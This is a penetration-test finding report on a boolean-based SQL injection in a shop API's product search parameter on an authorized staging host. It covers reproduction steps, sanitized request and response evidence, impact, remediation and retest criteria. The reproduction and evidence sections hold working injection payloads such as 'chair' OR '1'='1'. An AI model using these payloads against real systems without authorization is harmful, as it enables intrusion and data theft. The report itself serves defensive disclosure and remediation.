# F-002 — SQL Injection in Product Search Parameter

| Field | Value |
|---|---|
| Finding ID | F-002 |
| Title | SQL Injection in Product Search Parameter |
| Severity | High |
| CVSS v3.1 | 8.6 (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:L`) |
| Status | Open |
| OWASP | A03:2021 Injection |
| Affected Asset | `GET https://staging-api.shop.example/api/products?search=` |
| Environment | Staging (authorized) |
| Date Found | 2026-04-08 |
| Tester | Junior Penetration Tester |

## Summary

The product search parameter `search` was incorporated into a backend SQL query in an unsafe manner. A controlled boolean-based test caused a measurable difference in application behavior, confirming that user input influenced query logic. The issue was validated using non-destructive payloads; no data was modified or exfiltrated.

## Affected Endpoint(s)

- `GET /api/products?search={value}` (vulnerable)
- `GET /api/products` (base listing without `search` behaved normally)

## Preconditions

- No authentication required (public endpoint).
- Attacker can send crafted input to the `search` query parameter.

## Reproduction Steps

1. Send a normal search request:

```http
GET /api/products?search=chair HTTP/1.1
Host: staging-api.shop.example
Accept: application/json
```

2. Observe normal behavior (HTTP 200, filtered product results).
3. Send a boolean-true condition:

```http
GET /api/products?search=chair%27%20OR%20%271%27%3D%271 HTTP/1.1
Host: staging-api.shop.example
Accept: application/json
```

4. Observe a larger/different result set (query condition altered).
5. Send a boolean-false condition:

```http
GET /api/products?search=chair%27%20AND%20%271%27%3D%272 HTTP/1.1
Host: staging-api.shop.example
Accept: application/json
```

6. Observe an empty or reduced result set, confirming boolean-based injection behavior.

## Evidence (Sanitized)

### Normal request

```http
GET /api/products?search=chair HTTP/1.1
Host: staging-api.shop.example
Accept: application/json
```

### Normal response (excerpt)

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
  "query": "chair",
  "count": 2,
  "items": [
    {"id": 101, "sku": "SKU-1001", "name": "Office Chair", "price": 249.90},
    {"id": 118, "sku": "SKU-1180", "name": "Conference Chair", "price": 189.00}
  ]
}
```

### Boolean-true probe (sanitized)

```http
GET /api/products?search=chair%27%20OR%20%271%27%3D%271 HTTP/1.1
Host: staging-api.shop.example
Accept: application/json
```

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
  "query": "chair' OR '1'='1",
  "count": 128,
  "items": [
    {"id": 101, "sku": "SKU-1001", "name": "Office Chair", "price": 249.90},
    {"id": 102, "sku": "SKU-1002", "name": "Desk Lamp", "price": 39.90},
    "...": "truncated"
  ]
}
```

### Boolean-false probe (sanitized)

```http
GET /api/products?search=chair%27%20AND%20%271%27%3D%272 HTTP/1.1
Host: staging-api.shop.example
Accept: application/json
```

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
  "query": "chair' AND '1'='2",
  "count": 0,
  "items": []
}
```

**Observation:** The true/false payloads produced materially different results, indicating the injected condition was evaluated by the database query.

## Impact

- Unauthorized read access to database data (depending on query context and DB privileges).
- Potential data modification or deletion if the DB account has excessive privileges.
- Potential full database compromise in worst-case configurations.
- Exposure of sensitive business/customer data.

## Root Cause

User-supplied input (`search`) was concatenated into a SQL query without parameterization or safe query abstraction.

## Remediation

1. **Use parameterized queries/prepared statements** for all database access. Never concatenate user input into SQL.
2. **Use an ORM/query builder safely** (avoid raw string queries; parameterize when raw queries are required).
3. **Validate input** with allowlists (length, character set) as defense-in-depth.
4. **Apply least-privilege DB permissions.** The application DB user should only have required CRUD permissions on required tables.
5. **Disable verbose DB errors** in API responses.
6. **Add SAST rules** to flag string-concatenated queries.
7. **Add regression tests** with injection payloads for search/filter parameters.
8. **Consider WAF rules** as defense-in-depth (not primary control).

## Retest Criteria

- [ ] Boolean-based payloads no longer alter query behavior.
- [ ] Single quote / SQL metacharacters are handled safely.
- [ ] Search returns expected results for legitimate input.
- [ ] No SQL errors leaked in responses.
- [ ] Code review confirms parameterized query usage.
- [ ] Regression test added for `search` parameter and similar endpoints.

## References

- OWASP Top 10 2021 — A03: Injection
- OWASP WSTG — WSTG-INPV-05 Testing for SQL Injection
- CWE-89: Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection')
- PortSwigger Web Security Academy — SQL Injection (validation reference)
